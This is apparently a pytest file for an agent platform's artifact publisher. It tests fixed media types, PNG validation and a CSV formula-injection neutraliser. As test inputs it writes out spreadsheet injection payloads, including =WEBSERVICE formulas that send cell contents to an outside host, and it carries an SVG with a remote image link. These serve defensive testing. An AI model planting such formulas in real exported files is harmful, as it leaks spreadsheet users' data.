"""M5a Revision 17 (M5-5's design check, finding S2): a deliverable is published under the extension and media type of its kind,
never the type its producer registered, and a figure only when its bytes open as a PNG of a bounded size. Pure."""
from __future__ import annotations

import struct
import tracemalloc
import zlib
from typing import get_args

import pytest

from ds_agents.artifacts import media
from ds_agents.artifacts.media import CSV_MAX_BYTES, FIGURE_MAX_PIXELS, NOTEBOOK_MEDIA, csv_neutral, png_ok, published_as
from ds_agents.plan.ir import ArtifactKind

PARQUET = "application/vnd.apache.parquet"
OPAQUE = (".bin", "application/octet-stream")
HOSTILE = ("text/html", "image/svg+xml", "application/json", "text/csv", "")      # what a cell may register for any file
SVG = b'<svg xmlns="http://www.w3.org/2000/svg" width="4" height="4"><image href="https://example.invalid/x.png"/></svg>'
JPEG = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xd9"


def chunk(tag: bytes, body: bytes) -> bytes:
    return struct.pack(">I", len(body)) + tag + body + struct.pack(">I", zlib.crc32(tag + body))


def png_head(width: int, height: int, first: bytes = b"IHDR") -> bytes:
    """The signature and the first chunk (33 bytes) of an 8-bit greyscale PNG of width x height."""
    return b"\x89PNG\r\n\x1a\n" + chunk(first, struct.pack(">IIBBBBB", width, height, 8, 0, 0, 0, 0))


def png(width: int, height: int) -> bytes:
    """A whole PNG of width x height grey pixels."""
    rows = b"".join(b"\x00" + b"\x80" * width for _ in range(height))
    return png_head(width, height) + chunk(b"IDAT", zlib.compress(rows)) + chunk(b"IEND", b"")


HEAD = png_head(4, 4)


TABLE = {"report.md": (".md", "text/markdown"), "figure.png": (".png", "image/png"),
         "result.json": (".json", "application/json"), "spec.json": (".json", "application/json"),
         "method_choice.json": (".json", "application/json"), "profile.json": (".json", "application/json"),
         "evidence.json": (".json", "application/json"), "table.parquet": (".parquet", PARQUET)}


@pytest.mark.parametrize("kind", sorted(TABLE))
def test_each_kind_of_the_table_is_published_under_its_own_extension_and_type_whatever_was_registered(kind):
    assert {published_as(kind, registered) for registered in HOSTILE} == {TABLE[kind]}


@pytest.mark.parametrize(("registered", "expected"), [
    ("text/csv", (".csv", "text/csv")), ("Text/CSV; charset=utf-8", (".csv", "text/csv")), (PARQUET, (".parquet", PARQUET)),
    ("text/html", OPAQUE), ("image/svg+xml", OPAQUE), ("application/json", OPAQUE), ("", OPAQUE)])
def test_a_tabular_dataset_is_csv_or_parquet_as_registered_and_opaque_as_anything_else(registered, expected):
    assert published_as("dataset.tabular", registered) == expected


@pytest.mark.parametrize("kind", sorted(set(get_args(ArtifactKind)) - set(TABLE) - {"dataset.tabular"})
                         + ["report.html", "report.pdf", "no.such_kind"])
def test_every_other_kind_is_opaque_even_when_registered_as_html(kind):
    assert {published_as(kind, registered) for registered in HOSTILE} == {OPAQUE}


def test_a_notebook_deliverable_is_opaque_and_only_the_step_notebooks_are_ipynb():
    # a cell collects a notebook.ipynb deliverable, so its outputs are the model's; the platform builds the step notebooks
    assert published_as("notebook.ipynb", NOTEBOOK_MEDIA) == OPAQUE and NOTEBOOK_MEDIA == "application/x-ipynb+json"


def test_png_ok_accepts_a_real_png():
    assert png_ok(png(4, 4))


@pytest.mark.parametrize("data", [
    pytest.param(SVG, id="svg"), pytest.param(JPEG, id="jpeg"), pytest.param(b"", id="empty"),
    pytest.param(png_head(4, 256)[:23], id="truncated_header"),        # its 3 height bytes read 1: only the length refuses it
    pytest.param(png_head(0, 4), id="zero_width"), pytest.param(png_head(4, 0), id="zero_height"),
    pytest.param(png_head(4, 4, first=b"IDAT"), id="first_chunk_not_ihdr"),
    pytest.param(b"\x89PNG\r\n\x1a\x00" + HEAD[8:], id="signature_last_byte"),
    pytest.param(HEAD[:8] + b"IHDR" + HEAD[8:12] + HEAD[16:], id="ihdr_before_its_length"),    # in the head, not at 12
    pytest.param(b"<svg a='" + HEAD[8:] + b"'><!--" + HEAD[:8] + b"--></svg>", id="signature_not_at_byte_0"),
    # four zero bytes, then the signature and IHDR with its size at bytes 12-24: the signature is within the first 12 bytes
    pytest.param(b"\x00" * 4 + HEAD[:8] + HEAD[12:], id="signature_at_byte_4")])
def test_png_ok_refuses_what_is_no_png_with_pixels(data):
    assert not png_ok(data)


def test_png_ok_refuses_a_33_byte_head_declaring_more_pixels_than_the_bound():
    head = png_head(50_000, 50_000)
    assert len(head) == 33 and not png_ok(head)
    assert FIGURE_MAX_PIXELS == 16_777_216 == 4096 * 4096
    assert png_ok(png_head(4096, 4096)) and not png_ok(png_head(4097, 4096))
    assert png_ok(png_head(FIGURE_MAX_PIXELS, 1)) and not png_ok(png_head(FIGURE_MAX_PIXELS + 1, 1))


# --- the lead's security fix of 2026-11-17, ruling 3: a published CSV holds no formula a spreadsheet would run ------------------

BOM = b"\xef\xbb\xbf"
WEB = b'+WEBSERVICE(""http://h/?""&A1)"'                   # the rest of a quoted field that bridges a separator or a line end


@pytest.mark.parametrize(("data", "expected"), [
    pytest.param(b'=WEBSERVICE("http://h/?"&A1)', b'\'=WEBSERVICE("http://h/?"&A1)', id="equals"),
    pytest.param(b"@SUM(1)", b"'@SUM(1)", id="at"),
    pytest.param(b"+1+1", b"'+1+1", id="plus_expression"),
    pytest.param(b"-2+3", b"'-2+3", id="minus_expression"),
    pytest.param(b"x;=1+1", b"x;'=1+1", id="after_a_semicolon"),
    pytest.param(b"sep=|\nx|=1+1", b"sep=|\nx|'=1+1", id="after_the_hinted_separator"),
    pytest.param(BOM + b"=1+1", BOM + b"'=1+1", id="after_a_bom"),
    pytest.param(b'"=1+1"', b'"\'=1+1"', id="quoted"),
    pytest.param(b"a,  =1", b"a,  '=1", id="after_spaces"),
    pytest.param(b"a\t=1+1", b"a\t'=1+1", id="after_a_tab"),
    pytest.param(b'"a\r=1"', b'"a\r\'=1"', id="after_a_quoted_cr"),
    pytest.param(b"x\r\n@a\r\n", b"x\r\n'@a\r\n", id="after_a_crlf"),
    # in a ";" locale a comma CSV is one field per line: the line start's run is the whole line
    pytest.param(b"-1,0+WEBSERVICE(CHAR(104))", b"'-1,0+WEBSERVICE(CHAR(104))", id="signed_number_then_a_formula"),
    pytest.param(b"-0.5,a", b"'-0.5,a", id="known_cost_signed_number_then_text"),
    # round 4, A3-6 and B3-3: each ruled branch has a case that fails without it
    pytest.param(b"a,-1+A1", b"a,'-1+A1", id="signed_formula_after_a_separator"),
    pytest.param(b'a," =1"', b'a," \'=1"', id="quote_then_space"),
    pytest.param(BOM + b"sep=|\nx|=1", BOM + b"sep=|\nx|'=1", id="hint_after_a_bom"),
    pytest.param(BOM + b"sep=|\nx|=1+1", BOM + b"sep=|\nx|'=1+1", id="hint_after_a_bom_formula"),
    pytest.param(b'a,"=1+1"', b'a,"\'=1+1"', id="quoted_after_a_comma"),
    pytest.param(b'x;"@SUM(1)"', b'x;"\'@SUM(1)"', id="quoted_after_a_semicolon"),
    pytest.param(b'"  =1+1"', b'"  \'=1+1"', id="quote_then_spaces_at_a_line_start"),
    pytest.param(b"a;-1,0+WEBSERVICE(CHAR(104))", b"a;'-1,0+WEBSERVICE(CHAR(104))", id="run_ends_at_its_own_separator"),
    # round 4, A3-1: a skipped quote makes the field not plain, so no quoted signed value bridges into a formula
    pytest.param(b'a,"-2"', b'a,"\'-2"', id="known_cost_quoted_signed_number"),
    pytest.param(b'"-2",1', b'"\'-2",1', id="known_cost_quoted_signed_number_at_a_line_start"),
    pytest.param(b'sep=.\nx."-1.5' + WEB, b'sep=.\nx."\'-1.5' + WEB, id="quoted_sign_bridges_a_hinted_dot"),
    pytest.param(b'id,v\n1,"-1\n*0' + WEB, b'id,v\n1,"\'-1\n*0' + WEB, id="quoted_sign_bridges_an_lf"),
    pytest.param(b'id,v\r1,"-1\r*0' + WEB, b'id,v\r1,"\'-1\r*0' + WEB, id="quoted_sign_bridges_a_lone_cr"),
    pytest.param(b'"-1\n*0' + WEB, b'"\'-1\n*0' + WEB, id="quoted_sign_bridges_an_lf_at_a_line_start"),
    pytest.param(b'sep=,\nx,"-1,5' + WEB, b'sep=,\nx,"\'-1,5' + WEB, id="quoted_sign_bridges_a_hinted_comma"),
    pytest.param(b'x,"-1,5' + WEB, b'x,"\'-1,5' + WEB, id="quoted_sign_bridges_a_comma"),
    pytest.param(b'x\t"-1\t0+A1"', b'x\t"\'-1\t0+A1"', id="quoted_sign_bridges_a_tab"),
    # round 4, A3-2: every run of quotes and spaces at a field start is skipped, in any order
    pytest.param(b'a,""=1+1', b'a,""\'=1+1', id="empty_quoted_prefix"),
    pytest.param(b'a,""-1+A1', b'a,""\'-1+A1', id="empty_quoted_prefix_then_a_sign"),
    pytest.param(b'""=1+1', b'""\'=1+1', id="empty_quoted_prefix_at_a_line_start"),
    pytest.param(b'a, "=1+1"', b'a, "\'=1+1"', id="space_then_quote"),
    pytest.param(b' "=1+1"', b' "\'=1+1"', id="space_then_quote_at_a_line_start"),
    pytest.param(b'a," " =1', b'a," " \'=1', id="quote_space_quote_space"),
    # round 4: a first line starting "sep=" in any case names its fifth character, whatever follows on that line
    pytest.param(b"SEP=|\nx|=1+1", b"SEP=|\nx|'=1+1", id="upper_case_hint"),
    pytest.param(b"sep=| \nx|=1+1", b"sep=| \nx|'=1+1", id="hint_with_a_trailing_space"),
    pytest.param(b"Sep=|;\r\nx|=1", b"Sep=|;\r\nx|'=1", id="hint_with_more_on_its_line"),
    pytest.param("sep=§\nx§=1".encode(), "sep=§\nx§'=1".encode(), id="non_ascii_hint"),
    # round 5 (A4-2, B4-1, B4-2): each of these fails under one mutant round 4's tests let live. Security first: a field start
    # reached from two separators is judged against each one's run (the plain check's cache is keyed by position and separator)
    pytest.param(b'sep= \na, -1,0+WEBSERVICE("http://h/?"&A1)', b'sep= \na, \'-1,0+WEBSERVICE("http://h/?"&A1)',
                 id="space_hint_run_after_the_space_is_no_number"),
    pytest.param(b"sep= \n  -1,5", b"sep= \n  '-1,5", id="space_hint_run_after_the_space_at_a_line_start"),
    # any skipped quote makes a + or - run not plain, wherever it sits among the skipped quotes and spaces
    pytest.param(b'x," -1,5' + WEB, b'x," \'-1,5' + WEB, id="quoted_sign_after_a_quote_and_a_space"),
    pytest.param(b'x, "-1,5' + WEB, b'x, "\'-1,5' + WEB, id="quoted_sign_after_a_space_and_a_quote"),
    # several field starts that share one character (a hint naming the space or the quote) put one apostrophe there
    pytest.param(b"sep= \na  =1", b"sep= \na  '=1", id="space_hint_one_apostrophe"),
    pytest.param(b"sep= \na, =1", b"sep= \na, '=1", id="space_hint_one_apostrophe_after_a_comma"),
    pytest.param(b'sep="\na""=1', b'sep="\na""\'=1', id="quote_hint_one_apostrophe"),
    pytest.param(b'sep="\na,"=1', b'sep="\na,"\'=1', id="quote_hint_one_apostrophe_after_a_comma"),
    # a digit is a Unicode decimal digit: no other non-ASCII character, and no superscript (a digit, not a decimal one)
    pytest.param("a,-é".encode(), "a,'-é".encode(), id="a_letter_is_no_digit"),
    pytest.param("a,-²".encode(), "a,'-²".encode(), id="a_superscript_is_no_decimal_digit"),
    # at a line start only the first field must be a number: a sign that is the hinted separator leaves it empty
    pytest.param(b"sep=-\n-1", b"sep=-\n'-1", id="first_field_at_a_line_start_is_not_empty")])
def test_csv_neutral_puts_one_apostrophe_before_a_formula_at_any_field_start(data, expected):
    assert csv_neutral(data) == expected


@pytest.mark.parametrize("data", [
    pytest.param(b"-0.5", id="negative"), pytest.param(b"+3", id="positive"), pytest.param(b"1e-3", id="exponent"),
    pytest.param(b"a,-2,3", id="signed_field"), pytest.param(b"a,-2,b", id="signed_field_then_text"),
    pytest.param(b"-0.5,1.2", id="signed_line"), pytest.param(b'"a,b"', id="quoted"),
    pytest.param(b"a\t\tb\n", id="empty_tsv_field"), pytest.param(b"-1,,2;3\t4\n", id="numbers_and_empty_fields"),
    pytest.param(BOM + b"sep=;\nname;value\r\nA;-2\r\n\"B, \"\"x\"\"\";3.5e-2\r\n", id="clean_csv"),
    pytest.param(b"a,-1e-3\n-2.5E+4,1\n", id="signed_exponents"),                  # round 4, A3-6
    pytest.param(b"a, -2\n", id="spaces_then_a_signed_number"),
    # a digit is any Unicode decimal digit, as \d in round 3's text pattern: digits alone call no function
    pytest.param("a,-٣.٥\n-٣,\U0001D7CF\n".encode(), id="unicode_decimal_digits"),
    # round 5 (A4-2, B4-2): a lone CR ends a line-start run, and an empty last field at the end of the data is plain
    pytest.param(b"-1\r2,3\r", id="lone_cr_ends_the_line_start_run"), pytest.param(b"a\r-1\r", id="lone_cr_lines"),
    pytest.param(b"-1,", id="empty_last_field_at_the_end"), pytest.param(b"a\n-1,", id="empty_last_field_at_the_end_of_line_2")])
def test_csv_neutral_keeps_the_bytes_of_a_csv_without_a_formula(data):
    assert csv_neutral(data) == data


@pytest.mark.parametrize("data", [
    pytest.param(b"caf\xe9,1\n", id="latin_1"), pytest.param(BOM + b"\xff=1", id="bad_after_bom"),
    # an apostrophe separator would split each inserted apostrophe off its formula: the file is published opaque instead
    pytest.param(b"sep='\n=1+1\n", id="apostrophe_separator"),
    pytest.param(b"SEP='\nx'=1\n", id="upper_case_apostrophe_separator"),
    # round 4: with "=" as a separator the hint's own fifth character is a field start, and a NUL splits fields at it
    pytest.param(b"sep==\na,=1+1", id="equals_separator"),
    pytest.param(b"SEP==\nx;=WEBSERVICE(1)", id="upper_case_equals_separator"),
    pytest.param(b"sep=\n=1+1\n", id="hint_without_a_character"), pytest.param(b"SEP=", id="hint_alone_without_a_character"),
    pytest.param(b"Sep=\r\nx,=1\r\n", id="hint_without_a_character_crlf"),
    pytest.param("x,=1+1".encode("utf-16-le"), id="utf_16_le_without_a_bom"),
    pytest.param("x,=1+1".encode("utf-16-be"), id="utf_16_be_without_a_bom"),
    pytest.param("x,=WEBSERVICE(1)".encode("utf-32-le"), id="utf_32_le_without_a_bom"),
    pytest.param(b"a,b\x00\n=1+1\n", id="nul"),
    # round 5 (A4-2): a NUL anywhere, not only in the head (a UTF-16 tail after 20,000 bytes of ASCII)
    pytest.param(b"a,b\n" * 5000 + "x,=1+1".encode("utf-16-le"), id="nul_far_from_the_head")])
def test_csv_neutral_refuses_what_it_cannot_neutralise(data):
    assert csv_neutral(data) is None


def test_a_csv_over_the_cap_is_none_and_one_at_the_cap_is_neutralised():
    # round 4, A3-3 and B3-2: 32 MiB bounds what csv_neutral reads; the publisher names a larger CSV csv_too_large
    assert CSV_MAX_BYTES == 33_554_432 == 32 * 1024 * 1024
    at_cap = b"=1," + b"a" * (CSV_MAX_BYTES - 3)
    out = csv_neutral(at_cap)
    assert out is not None and len(out) == CSV_MAX_BYTES + 1 and out[:4] == b"'=1," and memoryview(out)[1:] == at_cap
    del out
    assert csv_neutral(at_cap + b"a") is None
    assert csv_neutral(b"=1", cap=1) is None and csv_neutral(b"=1", cap=2) == b"'=1"


SIZE = 1 << 19                                                  # a smaller cap for the memory tests: the use grows with the input


def sized(head: bytes, unit: bytes, tail: bytes = b"") -> bytes:
    body = unit * ((SIZE - len(head) - len(tail)) // len(unit))
    return head + body + tail


@pytest.mark.parametrize("data", [
    pytest.param(sized(b"", b"-,"), id="minus_comma"), pytest.param(sized(b"", b","), id="commas"),
    pytest.param(sized(b"", b"=\n"), id="equals_lines"), pytest.param(sized(b"", b"-1,"), id="one_line_of_signed_numbers"),
    pytest.param(sized(b"", b"x"), id="one_line_without_a_separator"), pytest.param(sized(b"-", b"1"), id="one_long_number"),
    pytest.param(sized(b"", b"a\n"), id="short_lines"), pytest.param(sized(b"", b"-1\r\n"), id="short_signed_lines"),
    pytest.param(sized(b"", b'"=",'), id="quoted_formulas"), pytest.param(sized(b"", "é,=".encode()), id="non_ascii_formulas"),
    pytest.param(sized(b"", b"=1,", "\U0001F600".encode()), id="ascii_and_one_astral_character"),
    pytest.param(sized(b"-", "٣".encode()), id="one_long_unicode_number"),
    pytest.param(sized(b"sep= \n", b" ", b"-1"), id="spaces_as_the_separator"),
    pytest.param(sized(b'sep="\n', b'"', b"-1"), id="quotes_as_the_separator")])
def test_csv_neutral_peaks_below_six_times_its_input_at_its_cap(data):
    # round 4, ruling 1e: no per-line sets, the lines and separators walked lazily, the output built once
    assert len(data) <= SIZE
    tracemalloc.start()
    try:
        tracemalloc.reset_peak()
        out = csv_neutral(data, cap=SIZE)
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert out is not None and peak < 6 * len(data)


@pytest.mark.parametrize("hint, char", [(b" ", b" "), (b'"', b'"')], ids=["space_hint", "quote_hint"])
def test_csv_neutral_skips_a_run_of_the_hint_once(monkeypatch, hint, char):
    # round 5, A5-1: the start inside a skipped run reuses it (media.py `if p >= run_end`); counted, not timed
    real, calls = media._SKIP, []

    class Counting:
        def match(self, data, pos):
            calls.append(pos)
            return real.match(data, pos)

    data = b"sep=" + hint + b"\n" + char * 2000 + b"-1"
    expected = csv_neutral(data, cap=len(data))
    monkeypatch.setattr(media, "_SKIP", Counting())
    assert csv_neutral(data, cap=len(data)) == expected and len(calls) <= 3, len(calls)
